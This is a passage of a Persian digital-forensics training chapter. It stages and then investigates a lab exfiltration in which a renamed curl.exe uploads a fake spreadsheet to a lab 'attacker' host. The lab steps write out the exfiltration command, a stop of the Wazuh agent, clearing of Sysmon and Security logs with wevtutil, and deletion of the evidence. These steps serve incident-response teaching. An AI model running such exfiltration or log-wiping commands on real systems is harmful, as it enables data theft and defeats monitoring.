| 09:05:51 | در cmd ‏it.admin : ‏`BonusCalc.exe -s -T ...\Q4_Bonus_2026.xlsx http://10.10.99.5:8080/` | ‏Zeek، دیسک |
| 09:07:29 و 09:07:31 | ‏`wevtutil cl` روی Sysmon و Security | فقط دیسک |
| 09:08:05 | ‏`del` روی exe و ZIP | فقط دیسک |
| 09:08:41 | ‏cmd بسته می‌شود، logoff ‏it.admin | فقط دیسک |
| 09:30 | ‏silence check ‏L1-02 : ‏WS01 ‏SILENT | ‏SRV-LNX01 |

‏`BonusCalc.exe` در واقع کپی `C:\Windows\System32\curl.exe` با نام دیگر است.
فایل `Q4_Bonus_2026.xlsx` در lab ساختگی است و هیچ داده‌ی واقعی ندارد.
سؤال پرونده : آیا `BonusCalc.exe` روی WS01 اجرا شد؟ کی؟ در session کدام حساب؟

### 3.1 توپولوژی

```mermaid
flowchart LR
  subgraph LAN["LAN 10.10.10.0/24"]
    WS01["WS01 10.10.10.21<br/>VM 121، مشکوک"]
    WS02["WS02 10.10.10.22<br/>ایستگاه تحلیل : EZ tools"]
    LNX["SRV-LNX01 10.10.10.30<br/>mount و collection و timeline"]
    WZ["Wazuh 10.10.10.50"]
    SO["so01 10.10.10.60<br/>Zeek"]
    MT["MikroTik 10.10.10.1"]
  end
  PVE["Proxmox host<br/>snapshot، image<br/>/mnt/evidence"]
  ATK["attacker 10.10.99.5<br/>http.server 8080"]
  WS01 --> MT --> ATK
  WS01 -. "agent 002" .-> WZ
  MT -. "mirror" .-> SO
  PVE -- "image از snapshot" --> LNX
  LNX -- "tar با hash" --> WS02
```

‏WS02 در این فصل ایستگاه تحلیل است، چون WS01 خودش evidence است.
در کار واقعی ایستگاه تحلیل یک ماشین جدا و خارج از دامنه‌ی مشتری است. در lab ما WS02 کافی است، ولی هر کاری روی آن کنی artifact خودش را روی WS02 می‌سازد، نه روی WS01.

### 3.2 شبیه‌سازی در lab

همه چیز فقط در lab ایزوله. داده‌ی واقعی نه، فقط فایل ساختگی.
پیش از شروع : `L1-03-pve-snapshots.sh` برای snapshot ‏pre روی VM‌های 121، 122، 130 و 199.

گام 1، روی WS02، ساخت بسته‌ی آموزشی (PowerShell عادی) :

```powershell
New-Item -ItemType Directory -Force C:\Lab\l202 | Out-Null
Copy-Item C:\Windows\System32\curl.exe C:\Lab\l202\BonusCalc.exe
'Q4 bonus calculator. Lab training file, L2-02.' | Set-Content C:\Lab\l202\README.txt
Compress-Archive -Path C:\Lab\l202\BonusCalc.exe, C:\Lab\l202\README.txt -DestinationPath C:\Lab\l202\Q4_Bonus_Tool.zip
Get-FileHash -Algorithm SHA1 C:\Windows\System32\curl.exe, C:\Lab\l202\BonusCalc.exe
scp C:\Lab\l202\Q4_Bonus_Tool.zip kali@10.10.99.5:/tmp/l202/
```

‏`Copy-Item` زمان LastWrite را نگه می‌دارد. پس زمان داخل ZIP همان زمان build فایل curl.exe است. همین بعدا در $MFT دیده می‌شود.
دو SHA1 باید یکی باشند. این hash مرجع است. یادداشتش کن.
‏`scp` نیاز دارد ssh روی Kali روشن باشد : `sudo systemctl start ssh`. بعد از کار خاموشش کن.

گام 2، روی attacker ‏(Kali، 10.10.99.5) :

```bash
mkdir -p /tmp/l202 && cd /tmp/l202 && timeout 7200 python3 -m http.server 8080 --bind 10.10.99.5 | tee ~/l202-server.log
```

همان الگوی L1-03 بخش canary است. `http.server` فقط GET و HEAD را جواب می‌دهد. به PUT جواب 501 می‌دهد. این عمدی است و در بخش 3.3 درسش را می‌بینی.

گام 3، روی WS01، یک روز قبل : یک فایل ساختگی `C:\Users\m.ahmadi\Documents\Finance\Q4_Bonus_2026.xlsx` با چند ردیف عدد بی‌معنی بساز.

گام 4، روی WS01 از کنسول Proxmox، به ترتیب جدول 3.0 :

| گام | با کدام حساب | کار |
|---|---|---|
| 4.1 | ‏`m.ahmadi` | ‏logon، Edge، آدرس `http://10.10.99.5:8080/Q4_Bonus_Tool.zip`. اگر Edge درباره‌ی دانلود HTTP هشدار داد، Keep |
| 4.2 | ‏`m.ahmadi` | در Downloads روی ZIP راست‌کلیک، Extract All. بعد `README.txt` را باز کن |
| 4.3 | ‏`m.ahmadi` | ‏Win+R : `runas /user:CORP\it.admin cmd`. ‏password را از vault ‏SOC-LAB |
| 4.4 | ‏`it.admin` در همان cmd | `sc stop WazuhSvc` |
| 4.5 | ‏`m.ahmadi` | در Explorer روی `BonusCalc.exe` دابل‌کلیک. اگر SmartScreen پرسید، Run anyway |
| 4.6 | ‏`it.admin` در cmd | `C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool\BonusCalc.exe -s -T C:\Users\m.ahmadi\Documents\Finance\Q4_Bonus_2026.xlsx http://10.10.99.5:8080/` |
| 4.7 | ‏`it.admin` در cmd | ‏`wevtutil cl Microsoft-Windows-Sysmon/Operational` و بعد `wevtutil cl Security` |
| 4.8 | ‏`it.admin` در cmd | ‏`del /q C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool\BonusCalc.exe C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool.zip` و بعد `exit` |

‏`curl -T` با URL ای که به `/` ختم شود، نام فایل را به انتهای URL اضافه می‌کند و درخواست PUT می‌فرستد.
معادل Atomic Red Team برای گام 4.7 در testهای T1070.001 هست (ID قدیمی، در ATT&CK v20.1 شده T1685.005). برای این فصل لازم نیست. دستی تمیزتر است.
بعد از تمرین : `sc start WazuhSvc` روی WS01 را تا آخر بخش 3.5 نزن. اول evidence.

### 3.3 ‏ticket و اولین نگاه به SIEM و NSM

ساعت 09:30، cron ‏silence check روی SRV-LNX01 (L1-02) :

```text
2027-01-18T09:30:02Z  WS01 agent        SILENT  last 2027-01-18 08:58:11Z, 31 min ago (max 30)
2027-01-18T09:30:02Z  WS02 agent        OK      last 2027-01-18 09:29:40Z, 0 min ago
```

‏`s.karimi` ‏(Tier 1) در 09:34 ticket ‏T-2020 را باز می‌کند.
اولین query در Wazuh Discover، بازه‌ی 08:20 تا 09:30 :

```text
agent.name:"WS01" AND (rule.id:506 OR data.win.system.eventID:(4624 OR 4648 OR 4672) OR rule.groups:"sysmon_event1")
```

نتیجه، خلاصه‌شده و ساختگی :

| ‏timestamp | ‏rule | خلاصه |
|---|---|---|
| 08:31:07 | ‏4624 | ‏`m.ahmadi`، LogonType 2، TargetLogonId ‏`0x5A1F3C` |
| 08:57:19 | ‏Sysmon 1 | ‏`C:\Windows\System32\runas.exe`، CommandLine ‏`"C:\Windows\system32\runas.exe" /user:CORP\it.admin cmd`، User ‏`CORP\m.ahmadi`، LogonId ‏`0x5A1F3C`، ParentImage ‏`explorer.exe` |
| 08:57:24 | ‏4648 | ‏Subject ‏`m.ahmadi` ‏(`0x5A1F3C`)، Target ‏`it.admin`، TargetServerName ‏`localhost`، ProcessName ‏`C:\Windows\System32\svchost.exe` |
| 08:57:24 | ‏4624 | ‏`it.admin`، LogonType 2، LogonProcessName ‏`seclogo`، IpAddress ‏`::1`، TargetLogonId ‏`0x6B2E91` |
| 08:57:24 | ‏4672 | ‏privilege‌های ویژه برای `0x6B2E91` |
| 08:57:25 | ‏Sysmon 1 | ‏`cmd.exe`، User ‏`CORP\it.admin`، LogonId ‏`0x6B2E91`، PID 3260 |
| 08:58:11 | ‏506 | ‏Wazuh agent stopped. ‏level 3 |

بعد از 08:58:11 هیچ چیز. نه Sysmon، نه Security.
‏rule ‏102201 (renamed curl) هیچ وقت fire نکرد. چون event ای به manager نرسید.

چند فیلد مهم :

- ‏`LogonProcessName = seclogo` و `IpAddress = ::1` : یعنی logon از سرویس Secondary Logon آمده، یعنی runas یا «Run as different user». منابع جامعه و rule ‏Elastic همین را می‌گویند.
- ‏`ProcessName` در 4648 برای runas ‏`svchost.exe` است، نه runas.exe. این را از تست خودم ندارم (بخش 10.4).
- ‏`TargetLogonId = 0x6B2E91` : شناسه‌ی session ‏it.admin. از این‌جا به بعد هر چیزی با این LogonId به همین session وصل است.
- چرا `m.ahmadi` به password ‏`it.admin` دسترسی دارد؟ این سؤال پرونده نیست، ولی root cause است. حساب مشترک helpdesk.

حالا Security Onion، ‏Hunt، بازه‌ی 08:40 تا 09:30 (syntax از L1-05) :

```text
event.dataset:http AND source.ip:10.10.10.21 AND destination.ip:10.10.99.5 | groupby http.method http.uri http.useragent
```

دو رکورد Zeek ‏http.log، ساختگی :

```json
{"ts":"2027-01-18T08:49:27.318Z","uid":"CqL2a91kT0x3Rr7Vfe","id.orig_h":"10.10.10.21","id.orig_p":50114,"id.resp_h":"10.10.99.5","id.resp_p":8080,"method":"GET","host":"10.10.99.5:8080","uri":"/Q4_Bonus_Tool.zip","user_agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 Edg/144.0.0.0","request_body_len":0,"response_body_len":281944,"status_code":200,"status_msg":"OK"}
{"ts":"2027-01-18T09:05:52.104Z","uid":"CmZ0b41yQ7n2Wd8Hc3","id.orig_h":"10.10.10.21","id.orig_p":50187,"id.resp_h":"10.10.99.5","id.resp_p":8080,"method":"PUT","host":"10.10.99.5:8080","uri":"/Q4_Bonus_2026.xlsx","user_agent":"curl/8.13.0","request_body_len":48213,"response_body_len":335,"status_code":501,"status_msg":"Unsupported method ('PUT')"}
```

فیلد به فیلد برای رکورد دوم :

- ‏`method = PUT` و `uri = /Q4_Bonus_2026.xlsx` : یک فایل با همین نام فرستاده شده.
- ‏`user_agent = curl/8.13.0` : برنامه‌ی فرستنده خودش را curl معرفی کرده. نسخه ساختگی است. روی WS02 ‏`curl.exe --version` نسخه‌ی واقعی lab را می‌دهد.
- ‏`request_body_len = 48213` : بایت‌هایی که از WS01 بیرون رفت.
- ‏`status_code = 501` : سرور PUT را قبول نکرد. junior می‌نویسد «آپلود ناموفق». غلط است. داده روی سیم رفت. 501 فقط می‌گوید سرور ذخیره‌اش نکرد، یا وانمود کرد که نکرد.

این‌که Zeek همه‌ی body را ببیند، به این بستگی دارد که سرور قبل از جواب 501 چقدر از body را خوانده. در lab خودت `conn.log` همان uid را هم ببین (`orig_bytes`).

تا این‌جا دو چیز داری که به یک نتیجه نمی‌رسند :
- ‏SIEM می‌گوید از 08:58 کور هستی.
- ‏NSM می‌گوید ساعت 09:05:52 برنامه‌ای که خودش را curl معرفی می‌کند، فایلی به نام `Q4_Bonus_2026.xlsx` را از WS01 فرستاده.

کدام برنامه؟ با کدام حساب؟ جوابش فقط روی دیسک WS01 است.
‏`b.tehrani` در 09:52 حادثه را اعلام می‌کند : INC-2027-002، ‏P2.
در 09:55 ‏password ‏`it.admin` روی DC01 با `t0.admin` ‏reset می‌شود. در 10:02 روی MikroTik ترافیک 10.10.10.21 به 10.10.99.0/24 ‏drop می‌شود (همان الگوی L2-01 بخش 3.8).
‏WS01 روشن می‌ماند. خاموش کردنش حافظه را از بین می‌برد و Shimcache را روی دیسک می‌نویسد، یعنی evidence را عوض می‌کند.

ثبت evidence از SIEM و NSM، با `L2-01-New-EvidenceItem.ps1` روی WS02 :

| ‏ID | زمان ثبت | منبع | شرح |
|---|---|---|---|
| E-001 | 10:05:40 | so01 | ‏export ‏Zeek ‏http و conn برای 10.10.10.21 به 10.10.99.5، از 08:40 تا 09:30 |
| E-002 | 10:08:15 | wazuh | ‏alert‌ها و archive ‏WS01، از 08:20 تا 09:30 |

### 3.4 ‏acquisition ‏1 : حافظه و image دیسک از snapshot

ترتیب volatility : اول حافظه. روی Proxmox host، ‏root :

```bash
qm snapshot 121 post_L202_20270118 --vmstate 1 --description "INC-2027-002 WS01 RAM+disk before any change"
qm listsnapshot 121
```

خروجی نمونه :

```text
`-> base_20261205             2026-12-05 08:31:12     L1-03 baseline
 `-> post_L202_20270118       2027-01-18 10:41:30     INC-2027-002 WS01 RAM+disk before any change
  `-> current                                         You are here!
```

‏`--vmstate 1` حافظه را هم ذخیره می‌کند. تحلیلش در L2-03 است.
یادداشت ارجاع snapshot را مثل L2-01 بنویس و ثبت کن : E-003، ساعت 10:42:10.

حالا image دیسک، از همان snapshot، نه از دیسک زنده :

```bash
/root/l202/L2-02-pve-image-disk.sh 121 post_L202_20270118 scsi0 /mnt/evidence/INC-2027-002 INC-2027-002
```

کجا : Proxmox host، ‏root.
پارامترها : ‏VM ID، نام snapshot، کلید دیسک در `qm config` ‏(`scsi0`)، پوشه‌ی خروجی روی دیسک evidence، شماره‌ی پرونده.
اسکریپت چه می‌کند : thin snapshot ‏LV را فعال می‌کند (`lvchange -ay -K`)، در kernel ‏read-only می‌کند (`blockdev --setro`)، با یک بار خواندن هم image می‌نویسد و هم hash می‌گیرد، بعد فایل و منبع را دوباره hash می‌کند.
فرض : storage ‏`local-lvm` از نوع LVM-thin است، همان L1-03. اگر ZFS یا directory است، اسکریپت متوقف می‌شود و باید راه دیگری بروی.

خروجی نمونه :

```text
imaging /dev/pve/snap_vm-121-disk-2_post_L202_20270118 (68719476736 bytes) -> /mnt/evidence/INC-2027-002/WS01-scsi0-post_L202_20270118-20270118T104412Z.raw
verifying image file ...
re-reading source ...
CASE            : INC-2027-002
ITEM            : raw image of scsi0 of VM 121 (WS01), read from snapshot post_L202_20270118
SOURCE DEVICE   : /dev/pve/snap_vm-121-disk-2_post_L202_20270118  (thin snapshot LV, volume local-lvm:vm-121-disk-2)
IMAGE FILE      : /mnt/evidence/INC-2027-002/WS01-scsi0-post_L202_20270118-20270118T104412Z.raw
SIZE (bytes)    : source 68719476736, image 68719476736
SHA256 stream   : 9c41e7d0a2b85f63...
SHA256 file     : 9c41e7d0a2b85f63...
SHA256 re-read  : 9c41e7d0a2b85f63...
RESULT          : OK
STARTED UTC     : 2027-01-18T10:44:12Z
done. Register /mnt/evidence/INC-2027-002/WS01-scsi0-post_L202_20270118-20270118T104412Z.raw.txt as evidence (L2-01-New-EvidenceItem.ps1) and keep the image read-only.
```

چطور تأیید کنی : سه hash یکی باشند و `RESULT : OK`. اگر `MISMATCH` دیدی، image را استفاده نکن. علت معمول : snapshot ‏LV در حین خواندن عوض شده، یا دیسک مقصد خطا داده.
فایل یادداشت (`.raw.txt`) را به WS02 ببر و ثبت کن : E-004، ساعت 10:59:02. image روی Proxmox host می‌ماند.

‏image شامل حافظه نیست. snapshot شامل حافظه است. دو قلم جدا، دو ID جدا.
این image حدود 64 GB است. دیسک evidence باید جا داشته باشد و روی دیسک فیزیکی دیگری جز thin pool باشد (L1-03 بخش 2.9 : snapshot، backup نیست).

### 3.5 ‏acquisition ‏2 : ‏triage collection از روی image

روی image کامل نمی‌شود سریع کار کرد. یک کپی کاری می‌سازی، read-only به SRV-LNX01 وصلش می‌کنی و فقط artifact‌ها را بیرون می‌کشی.

روی Proxmox host :

```bash
cd /mnt/evidence/INC-2027-002
cp --sparse=always WS01-scsi0-post_L202_20270118-20270118T104412Z.raw work-WS01-scsi0.raw
sha256sum work-WS01-scsi0.raw          # must equal 9c41e7d0a2b85f63...
qm set 130 --scsi1 /mnt/evidence/INC-2027-002/work-WS01-scsi0.raw,ro=1
```

‏`ro=1` دیسک را برای VM فقط‌خواندنی می‌کند. این لایه‌ی اول write protection است.
‏Proxmox فقط به `root` اجازه می‌دهد مسیر دلخواه فایل را به VM وصل کند. پشتیبانی `ro` برای `scsi` و عبور مسیر مطلق را در مستندات Proxmox چک کن (بخش 10.4).
روی کپی کاری کار کن. اگر چیزی خراب شد، اصل دست نخورده است.

روی SRV-LNX01 ‏(10.10.10.30)، ‏root :

```bash
lsblk -f /dev/sdb
/root/l202/L2-02-collect-from-image.sh /dev/sdb INC-2027-002 WS01 /cases/INC-2027-002
```

‏`lsblk -f` باید یک پارتیشن NTFS بزرگ نشان دهد، مثلا `/dev/sdb3`. اگر `BitLocker` دیدی، این راه بسته است (بخش 2.3).
اسکریپت چه می‌کند : `blockdev --setro` روی دیسک و پارتیشن (لایه‌ی دوم)، mount با `ntfs-3g` و `ro,show_sys_files,streams_interface=windows`، کپی artifact‌ها با حفظ مسیر، manifest با SHA256، یک tar و hash آن.
‏`show_sys_files` فایل‌های `$MFT` و `$Extend` را قابل دیدن می‌کند. `streams_interface=windows` اجازه می‌دهد `$UsnJrnl:$J` را با نام stream بخوانی.

خروجی نمونه، کوتاه‌شده :

```text
2027-01-18T11:05:40Z  case INC-2027-002 host WS01 device /dev/sdb partition /dev/sdb3 operator analyst
2027-01-18T11:05:40Z  blockdev ro: 1 1
2027-01-18T11:05:41Z  mounted /dev/sdb3 on /mnt/l202-WS01-20270118T110540Z (ro)
2027-01-18T11:08:52Z  copied 1873 files
2027-01-18T11:09:03Z  manifest: 1873 entries
2027-01-18T11:09:12Z  tar /cases/INC-2027-002/evidence/WS01-triage-from-image-20270118T110540Z.tar 2214510592 bytes
```

چه چیزی را چک کن :
- خط `MISSING required artifact` نباید باشد.
- ‏`blockdev ro: 1 1` یعنی هر دو read-only هستند.
- حجم tar حدود 2 GB. اگر چند ده MB شد، احتمالا `$J` یا event log‌ها کپی نشده‌اند.

‏volume ای که از snapshot ماشین روشن آمده «unclean» است. `ntfs-3g` آن را فقط‌خواندنی mount می‌کند و `$LogFile` را replay نمی‌کند. یعنی چند ثانیه‌ی آخر تغییرات metadata ممکن است نباشد. برای سؤال ما مهم نیست. در گزارش بنویسش.

‏tar را به WS02 ببر، hash را مقایسه کن و ثبت کن :

```powershell
scp analyst@10.10.10.30:/cases/INC-2027-002/evidence/WS01-triage-from-image-20270118T110540Z.tar* C:\Cases\INC-2027-002\evidence\
(Get-FileHash C:\Cases\INC-2027-002\evidence\WS01-triage-from-image-20270118T110540Z.tar -Algorithm SHA256).Hash.ToLower()
Get-Content C:\Cases\INC-2027-002\evidence\WS01-triage-from-image-20270118T110540Z.tar.sha256
C:\Cases\L2-01-New-EvidenceItem.ps1 -CaseId INC-2027-002 -CaseRoot C:\Cases\INC-2027-002 `
  -Path C:\Cases\INC-2027-002\evidence\WS01-triage-from-image-20270118T110540Z.tar `
  -SourceHost 'WS01 (VM 121), image of snapshot post_L202_20270118' -Description 'Triage collection from image, L2-02-collect-from-image.sh' `
  -Method 'ntfs-3g ro mount on SRV-LNX01, cp, sha256 manifest' -CollectedBy 'b.tehrani' -Sensitivity CONFIDENTIAL-PERSONAL-DATA
New-Item -ItemType Directory -Force C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z | Out-Null
tar.exe -xf C:\Cases\INC-2027-002\evidence\WS01-triage-from-image-20270118T110540Z.tar -C C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z
```

این قلم E-005 می‌شود، ساعت 11:10:03.
‏`-Sensitivity CONFIDENTIAL-PERSONAL-DATA` چون NTUSER.DAT، history مرورگر و SAM در آن است. این داده‌ی شخصی کارمند است.
همه‌ی کار بعدی روی پوشه‌ی `work` است، نه روی tar.
یک مشکل عملی : Defender روی WS02 ممکن است فایل‌های collection را اسکن یا قفل کند. برای پوشه‌ی `C:\Cases` یک exclusion با ticket بگذار و در evidence log بنویس. بدون exclusion، ممکن است ابزاری خطای دسترسی بدهد.

### 3.6 وقتی hypervisor نداری : ‏live triage و license

لپ‌تاپ فیزیکی، دفتر دور، مشتری بدون hypervisor. سه راه داری.

‏`L2-02-Collect-WinTriage.ps1` روی خود ماشین، PowerShell با دسترسی admin :

```powershell
.\L2-02-Collect-WinTriage.ps1 -CaseId INC-2027-002 -Destination E:\INC-2027-002
```

پارامترها : `-CaseId` شماره‌ی پرونده، `-Destination` روی یک volume دیگر (USB با NTFS)، `-IncludeSamSecurity` فقط اگر پرونده لازم دارد.
اسکریپت یک shadow copy می‌سازد، artifact‌ها را با `robocopy /B` کپی می‌کند، `fsutil usn readjournal C: csv` را به متن می‌برد، shadow را پاک می‌کند، manifest و tar و hash می‌سازد.
تأیید : خط آخر `sha256` را با فایل `.tar.sha256` مقایسه کن. در `collection-log.txt` دنبال `FAILED` بگرد.

سه محدودیت که باید در گزارش بیاوری :
- ‏`$MFT` و `$J` خام را نمی‌گیرد. ‏API معمولی Windows این‌ها را باز نمی‌کند.
- خودش artifact می‌سازد : Prefetch برای robocopy و fsutil و tar، event‌های VSS، رکورد USN. زمان شروع را بنویس. هر چیزی بعد از آن روی این ماشین، بخشی‌اش کار توست.
- شبیه حمله است : shadow copy و خواندن hive‌ها. قبل از اجرا در ticket اعلام کن، وگرنه rule ‏102214 یا rule‌های EDR تیم خودت را بیدار می‌کند.

‏KAPE : استاندارد صنعت، با target‌هایی مثل `!SANS_Triage` و `KapeTriage` که $MFT و $J را هم با parser خام می‌گیرند.
‏license : طبق صفحه‌ی Kroll، نسخه‌ی رایگان برای استفاده‌ی غیرتجاری است. برای کار پولی با مشتری، یعنی همان پروژه‌ی مستقلی که هدف توست، Enterprise License لازم است. در lab شخصی برای یادگیری مشکلی نیست.
‏Velociraptor ‏offline collector : ‏open source، با parser ‏NTFS خودش، $MFT و $J را هم می‌گیرد. در L3-04 می‌سازیمش. برای کار مشتری بدون هزینه‌ی license این راه توست.

### 3.7 ‏parse : همه‌ی ابزارها در یک اجرا

‏EZ tools را در پنجره‌ی build دانلود کن، چون LAN ‏lab اینترنت ندارد (L1-03). اسکریپت رسمی `Get-ZimmermanTools.ps1` همه را می‌گیرد.
نسخه‌های 2026.11 ‏build ‏.NET 10 هستند. runtime ‏.NET 10 روی WS02 لازم است، و برای Timeline Explorer نسخه‌ی Desktop ‏runtime. hash هر exe و نسخه‌اش را در یادداشت پرونده ثبت کن.
‏map‌های EvtxECmd را هم همان موقع با `EvtxECmd.exe --sync` به‌روز کن.

اجرا روی WS02، Windows PowerShell 5.1، با حساب عادی تحلیل‌گر. نه با `it.admin` : آن حساب بخشی از همین حادثه است.

```powershell
.\L2-02-Invoke-EZParse.ps1 -SourceRoot C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C `
  -OutDir C:\Cases\INC-2027-002\parsed -EZRoot C:\Tools\EZ -Keywords bonuscalc,q4_bonus
```

پارامترها : `-SourceRoot` ریشه‌ی volume در collection، `-OutDir` بیرون از collection (اسکریپت چک می‌کند)، `-EZRoot` محل ابزارها، `-Keywords` برای `-k` ‏PECmd.
اسکریپت چه می‌کند : هر ابزار را با سوییچ‌های بخش 7 اجرا می‌کند، خط فرمان و نسخه و exit code را در `parse-log.txt` می‌نویسد، و PCA را خودش parse می‌کند.
تأیید : خط آخر `parse-log.txt` باید `END   failures: 0` باشد. اگر نبود، `_stderr_<tool>.txt` را بخوان.

خروجی نمونه :

```text
2027-01-18T11:20:14Z  START source C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C -> C:\Cases\INC-2027-002\parsed, EZRoot C:\Tools\EZ, operator CORP\b.tehrani on WS02
2027-01-18T11:20:14Z  RUN   PECmd.exe -d C:\Cases\...\C\Windows\Prefetch --csv C:\Cases\INC-2027-002\parsed\PECmd -q --mp -k bonuscalc,q4_bonus (version 2026.11.0)
2027-01-18T11:20:31Z  EXIT  PECmd code 0 in 17 s
2027-01-18T11:20:31Z  RUN   AmcacheParser.exe -f C:\Cases\...\Amcache.hve -i --csv C:\Cases\INC-2027-002\parsed\Amcache --mp (version 2026.11.0)
...
2027-01-18T11:33:48Z  SRUM  first attempt failed: running esentutl /r sru /i on the WORKING COPY, then retrying
2027-01-18T11:34:20Z  EXIT  SRUM_retry code 0 in 29 s
2027-01-18T11:34:21Z  PCA   PcaAppLaunchDic.txt: 212 lines, encoding windows-1252
2027-01-18T11:34:21Z  PCA   PcaGeneralDb0.txt: 1488 lines, encoding utf-16
2027-01-18T11:34:22Z  END   failures: 0
```

دو خط مهم :
- ‏SRUM اول شکست خورد و بعد از `esentutl` روی کپی کاری درست شد. پایگاه از ماشین روشن dirty بود. این را در گزارش بنویس : بازیابی روی کپی انجام شد، نه روی evidence.
- ‏encoding دو فایل PCA فرق دارد. نمونه است، ولی نشان می‌دهد چرا اسکریپت encoding را حدس می‌زند به‌جای این‌که فرض کند.

‏`operator CORP\b.tehrani` : در lab حساب دامنه‌ای عادی برای خودت بساز. نام نقش از L2-01 است.

### 3.8 ‏Prefetch با PECmd

اول یک نگاه سریع به یک فایل، روی WS02 :

```powershell
C:\Tools\EZ\PECmd.exe -f "C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Windows\Prefetch\BONUSCALC.EXE-4A6F1B2C.pf" --mp
```

‏`-f` یک فایل، `-d` یک پوشه. `--mp` زمان‌ها را با دقت بیشتر نشان می‌دهد. `-k` فقط فایل‌هایی را که کلمه‌ی کلیدی در فهرست فایل‌هایشان دارند برجسته می‌کند. `--csv` خروجی CSV.

خروجی، ساختگی و کوتاه‌شده. شکل خروجی نسخه به نسخه کمی فرق دارد :

```text
Created on: 2027-01-18 09:03:51.2841207
Modified on: 2027-01-18 09:06:01.7730458
Last accessed on: 2027-01-18 09:06:01.7730458

Executable name: BONUSCALC.EXE
Hash: 4A6F1B2C
File size (bytes): 9,214
Version: Windows 10 or Windows 11

Run count: 2
Last run: 2027-01-18 09:05:51.6012384
Other run times: 2027-01-18 09:03:41.4407712

Volume information:
#0: Name: \VOLUME{01db4f2a3c5e7d10-a2c491f7} Serial: A2C491F7 Created: 2026-12-04 10:12:33 Directories: 14 File references: 41

Files referenced: 41
00: \VOLUME{01db4f2a3c5e7d10-a2c491f7}\WINDOWS\SYSTEM32\NTDLL.DLL
01: \VOLUME{01db4f2a3c5e7d10-a2c491f7}\USERS\M.AHMADI\DOWNLOADS\Q4_BONUS_TOOL\BONUSCALC.EXE (Executable: True)
...
27: \VOLUME{01db4f2a3c5e7d10-a2c491f7}\USERS\M.AHMADI\DOCUMENTS\FINANCE\Q4_BONUS_2026.XLSX (Keyword: True)
...
```

فیلد به فیلد :

- ‏`Executable name` و `Hash` : نام exe و hash مسیر. همان `4A6F1B2C` در نام فایل .pf.
- ‏`Run count: 2` : دو اجرا تا لحظه‌ی collection.
- ‏`Last run` و `Other run times` : زمان‌های داخل فایل. 09:05:51 با Zeek ‏(09:05:52) یک ثانیه فاصله دارد. این همان اجرای دوم است.
- ‏`Created on` : ‏09:03:51، ده ثانیه بعد از اجرای اول. ‏`Modified on` : ‏09:06:01، ده ثانیه بعد از اجرای دوم. این‌ها زمان فایل .pf روی دیسک‌اند، نه زمان اجرا. فاصله‌ی حدود 10 ثانیه همان رفتار مستند Prefetcher است.
- ‏`Files referenced` : فایل‌هایی که process در 10 ثانیه‌ی اول باز کرد. خط 27 طلاست : `Q4_BONUS_2026.XLSX`. برنامه‌ای به نام BonusCalc فایل bonus را باز کرده.
- ‏`Volume` : ‏serial ‏`A2C491F7`. اگر exe از USB اجرا شده بود، این‌جا volume دیگری می‌دیدی.

چه چیزی عادی است و چه چیزی مشکوک :
- عادی : exe در `Program Files` با run count بالا و volume ‏C.
- مشکوک : exe با نام «بی‌خطر» از `Downloads`، run count پایین، و در فهرست فایل‌ها یک سند حساس. یا volume ای که با C فرق دارد.

یک محدودیت : این‌که فهرست `Files referenced` مال آخرین اجراست یا ترکیب چند اجرا، را با قطعیت نمی‌دانم (بخش 10.4). در گزارش بنویس «در فهرست فایل‌های Prefetch آمده»، نه «در اجرای دوم باز شد».

حالا کل پوشه. در خروجی CSV ‏(`PECmd\*_PECmd_Output.csv`) دنبال process‌های دیگر همان بازه بگرد :

| ‏ExecutableName | ‏RunCount | ‏LastRun | ‏PreviousRun0 | ‏SourceFilename |
|---|---|---|---|---|
| RUNAS.EXE | 1 | 2027-01-18 08:57:19 | – | ‏RUNAS.EXE-3C1F09A2.pf |
| SC.EXE | 3 | 2027-01-18 08:58:09 | 2027-01-11 14:20:03 | ‏SC.EXE-0E5B2D71.pf |
| BONUSCALC.EXE | 2 | 2027-01-18 09:05:51 | 2027-01-18 09:03:41 | ‏BONUSCALC.EXE-4A6F1B2C.pf |
| WEVTUTIL.EXE | 2 | 2027-01-18 09:07:31 | 2027-01-18 09:07:29 | ‏WEVTUTIL.EXE-91D0A4E5.pf |

این جدول به‌تنهایی زنجیره را نشان می‌دهد : runas، توقف سرویس، اجرای exe، پاک کردن log.
ولی Prefetch هیچ‌کدام را به یک حساب وصل نمی‌کند. `sc.exe` در 08:58:09 ممکن است کار هر کسی باشد.
‏`del` در Prefetch نیست. `del` دستور داخلی cmd است، process جدا نمی‌سازد.

### 3.9 ‏Amcache با AmcacheParser

```powershell
C:\Tools\EZ\AmcacheParser.exe -f "C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Windows\AppCompat\Programs\Amcache.hve" -i --csv C:\Cases\INC-2027-002\parsed\Amcache --mp
```

‏`-i` ‏file entry‌های مربوط به program‌ها را هم بیرون می‌دهد. ‏`.LOG1` و `.LOG2` کنار hive هستند، پس ابزار آن‌ها را در حافظه اعمال می‌کند.
فایل مهم : `*_Amcache_UnassociatedFileEntries.csv`. ‏exe ای که نصب نشده و به برنامه‌ای وصل نیست، این‌جاست.

ردیف BonusCalc، ساختگی، ستون‌ها کوتاه‌شده :

| ستون | مقدار |
|---|---|
| ‏FileKeyLastWriteTimestamp | 2027-01-18 09:03:42 |
| ‏SHA1 | ‏`5f3e0c2a91b7d4e8...` |
| ‏FullPath | ‏`c:\users\m.ahmadi\downloads\q4_bonus_tool\bonuscalc.exe` |
| ‏Name | ‏`bonuscalc.exe` |
| ‏ProductName | ‏`the curl executable` |
| ‏Version | 8.13.0 |
| ‏LinkDate | 2026-10-14 05:22:18 |
| ‏Size | 612352 |
| ‏IsOsComponent | ‏False |

فیلد به فیلد :
- ‏`SHA1` : این را با hash مرجع گام 1 مقایسه کن، یا با `Get-FileHash -Algorithm SHA1 C:\Windows\System32\curl.exe` روی WS02 با همان build و همان patch. یکی است. پس فایل، curl.exe خود Windows است.
